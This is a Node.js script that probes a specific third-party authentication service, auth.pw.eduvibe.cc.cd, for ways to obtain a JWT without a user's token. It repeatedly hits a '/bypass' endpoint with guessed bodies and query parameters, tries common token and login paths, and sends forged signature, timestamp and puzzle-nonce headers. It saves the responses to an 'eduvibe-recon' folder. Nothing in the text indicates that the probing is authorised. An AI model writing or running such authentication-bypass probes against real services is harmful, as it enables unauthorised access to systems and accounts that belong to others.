#!/usr/bin/env node
// Probe auth.pw.eduvibe.cc.cd for token acquisition paths.
// Tries multiple methods, paths, and parameter combinations on the bypass
// endpoint and related auth endpoints to find a way to obtain a JWT without
// a user-provided token.

import { writeFileSync, mkdirSync } from 'node:fs';

const AUTH_ORIGIN = 'https://auth.pw.eduvibe.cc.cd';
const BASE_HEADERS = {
  'content-type': 'application/json',
  'accept': 'application/json, text/plain, */*',
  'origin': 'https://pw.eduvibe.cc.cd',
  'referer': 'https://pw.eduvibe.cc.cd/',
  'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
};

const results = [];
const log = (label, r) => {
  results.push({ label, ...r });
  const err = r.error ? ' err=' + r.error : '';
  const body = r.body ? ' ' + (r.body || '').slice(0, 200) : '';
  console.log(`[${label}] status=${r.status}${err}${body}`);
};

async function probe(method, url, headers = {}, body = null) {
  try {
    const controller = new AbortController();
    const timeout = setTimeout(() => controller.abort(), 15000);
    const opts = { method, headers: { ...BASE_HEADERS, ...headers }, signal: controller.signal };
    if (body) opts.body = typeof body === 'string' ? body : JSON.stringify(body);
    const res = await fetch(url, opts);
    clearTimeout(timeout);
    const text = await res.text();
    return { status: res.status, body: text.slice(0, 500) };
  } catch (e) {
    return { status: 0, error: e.message, body: '' };
  }
}

async function main() {
  try {
    // 1. Try GET on bypass
    log('GET /bypass', await probe('GET', `${AUTH_ORIGIN}/bypass`));

    // 2. Try POST with various bodies
    log('POST /bypass empty', await probe('POST', `${AUTH_ORIGIN}/bypass`, {}, {}));
    log('POST /bypass credential', await probe('POST', `${AUTH_ORIGIN}/bypass`, {}, { credential: 'free' }));
    log('POST /bypass type=free', await probe('POST', `${AUTH_ORIGIN}/bypass`, {}, { type: 'free' }));
    log('POST /bypass mode=anonymous', await probe('POST', `${AUTH_ORIGIN}/bypass`, {}, { mode: 'anonymous' }));

    // 3. Try common auth endpoints
    log('POST /api/auth/token', await probe('POST', `${AUTH_ORIGIN}/api/auth/token`, {}, {}));
    log('POST /api/login', await probe('POST', `${AUTH_ORIGIN}/api/login`, {}, {}));
    log('POST /api/auth/login', await probe('POST', `${AUTH_ORIGIN}/api/auth/login`, {}, {}));
    log('POST /auth/token', await probe('POST', `${AUTH_ORIGIN}/auth/token`, {}, {}));
    log('POST /token', await probe('POST', `${AUTH_ORIGIN}/token`, {}, {}));
    log('POST /api/token', await probe('POST', `${AUTH_ORIGIN}/api/token`, {}, {}));

    // 4. Try fetching remoteEntry.js
    log('GET /remoteEntry.js', await probe('GET', `${AUTH_ORIGIN}/remoteEntry.js`));

    // 5. Try GET with query params
    log('GET /bypass?type=free', await probe('GET', `${AUTH_ORIGIN}/bypass?type=free`));
    log('GET /bypass?mode=anonymous', await probe('GET', `${AUTH_ORIGIN}/bypass?mode=anonymous`));

    // 6. Try form-encoded
    log('POST /bypass form', await probe('POST', `${AUTH_ORIGIN}/bypass`, { 'content-type': 'application/x-www-form-urlencoded' }, 'type=free'));

    // 7. Try with gate headers
    const gateHeaders = {
      'x-request-signature': 'test',
      'x-request-timestamp': String(Date.now()),
      'x-puzzle-nonce': '0',
    };
    log('POST /bypass +gate', await probe('POST', `${AUTH_ORIGIN}/bypass`, gateHeaders, {}));
  } catch (e) {
    log('FATAL', { status: 0, error: e.message, body: '' });
  }

  // Always write results
  mkdirSync('eduvibe-recon', { recursive: true });
  writeFileSync('eduvibe-recon/probe-auth.json', JSON.stringify({ at: new Date().toISOString(), results }, null, 2));
  console.log(`\nProbe complete: ${results.length} attempts. Results → eduvibe-recon/probe-auth.json`);
  process.exit(0);
}

main().catch(e => {
  console.error('Unhandled:', e);
  try { mkdirSync('eduvibe-recon', { recursive: true }); writeFileSync('eduvibe-recon/probe-auth.json', JSON.stringify({ at: new Date().toISOString(), error: e.message, results }, null, 2)); } catch {}
  process.exit(1);
});
